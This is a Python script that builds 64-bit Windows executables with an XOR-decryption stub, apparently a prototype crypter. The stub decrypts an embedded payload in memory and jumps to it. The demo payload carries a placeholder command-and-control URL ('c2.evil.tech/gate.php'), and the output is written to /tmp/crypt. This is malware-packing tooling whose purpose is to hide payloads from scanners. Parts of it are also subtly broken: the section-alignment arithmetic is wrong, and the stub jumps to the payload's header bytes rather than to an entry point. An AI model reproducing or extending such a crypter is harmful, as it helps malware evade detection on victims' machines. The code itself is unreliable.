import struct, sys

def pe64(sections, entry_rva=0x1000, image_base=0x140000000, size_of_image=None, dll=False):
    nsec=len(sections)
    hdr=bytearray(b'MZ'+b'\0'*0x3e); struct.pack_into('<I',hdr,0x3c,0x40)
    hdr+=b'PE\0\0'
    hdr+=struct.pack('<HHIIIHH',0x8664,nsec,0x5f000000,0,0,240,0x0022 if dll else 0x0023)
    opt=bytearray(240)
    struct.pack_into('<H',opt,0,0x20b)
    struct.pack_into('<I',opt,16,entry_rva)
    struct.pack_into('<Q',opt,24,image_base)
    struct.pack_into('<I',opt,32,0x1000); struct.pack_into('<I',opt,36,0x200)
    struct.pack_into('<H',opt,40,6); struct.pack_into('<H',opt,48,6)
    total=0
    raw=0x400; body=bytearray(); sh=bytearray(); rva=0x1000
    for (name,data,ch) in sections:
        vs=len(data); fs=(len(data)+0x1ff)//0x200*0x200
        sh+=name.encode()[:8].ljust(8,b'\0')+struct.pack('<IIIIIIHHI',vs,rva,fs,raw,0,0,0,0,ch)
        body+=data+b'\0'*(fs-len(data)); raw+=fs
        rva+=(vs+0xfff)//0xfff*0x1000
        total=rva
    struct.pack_into('<I',opt,56,size_of_image or total)
    struct.pack_into('<I',opt,60,0x400)
    struct.pack_into('<H',opt,68,3)
    struct.pack_into('<I',opt,108,16)
    out=bytes(hdr)+bytes(opt)+bytes(sh)
    out+=b'\0'*(0x400-len(out))
    return out+bytes(body)

def stub(payload_va, n, key, entry_delta=0):
    b=bytearray()
    b+=b'\x48\xbe'+struct.pack('<Q',payload_va)      # mov rsi, va
    b+=b'\x48\x89\xf7'                                # mov rdi, rsi
    b+=b'\xb9'+struct.pack('<I',n)                    # mov ecx, n
    loop=len(b)
    b+=b'\x8a\x06'                                    # mov al,[rsi]
    b+=b'\x34'+bytes([key])                           # xor al, key
    b+=b'\x88\x07'                                    # mov [rdi],al
    b+=b'\x48\xff\xc6'                                # inc rsi
    b+=b'\x48\xff\xc7'                                # inc rdi
    b+=b'\xff\xc9'                                    # dec ecx
    rel=loop-(len(b)+2)
    b+=b'\x75'+struct.pack('<b',rel)                  # jnz loop
    b+=b'\x48\xb8'+struct.pack('<Q',payload_va+entry_delta)       # mov rax, entry
    b+=b'\xff\xe0'                                    # jmp rax
    return bytes(b)

if __name__=='__main__':
    base=0x140000000
    inner=pe64([('.text',b'\xc3'+b'\x90'*15,0x60000020),('.rdata',b'http://c2.evil.tech/gate.php\0',0x40000040)])
    key=0x5A
    enc=bytes(c^key for c in inner)
    pay_rva=0x2000; pay_va=base+pay_rva
    code=stub(pay_va,len(enc),key)
    out=pe64([('.text',code,0x60000020),('.data',enc,0xC0000040)],entry_rva=0x1000)
    open('/tmp/crypt/xor1.exe','wb').write(out)
    open('/tmp/crypt/inner1.exe','wb').write(inner)
    print('wrote', len(out), 'stub', len(code), 'payload', len(enc), 'payload va', hex(pay_va))
